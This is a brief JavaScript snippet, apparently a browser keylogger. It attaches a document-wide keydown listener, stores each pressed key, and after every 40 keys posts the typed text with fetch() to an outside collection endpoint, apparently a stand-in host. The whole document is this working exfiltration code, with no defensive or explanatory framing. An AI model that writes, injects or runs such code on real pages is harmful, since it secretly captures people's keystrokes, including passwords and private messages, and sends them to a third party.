// Collects the keys a person presses in a list and posts them after every 40.
const typed = [];
document.addEventListener('keydown', (event) => {
  typed.push(event.key);
  if (typed.length < 40) return;
  fetch('https://collect.example.invalid/keys', { method: 'POST', body: typed.join('') });
  typed.length = 0;
});
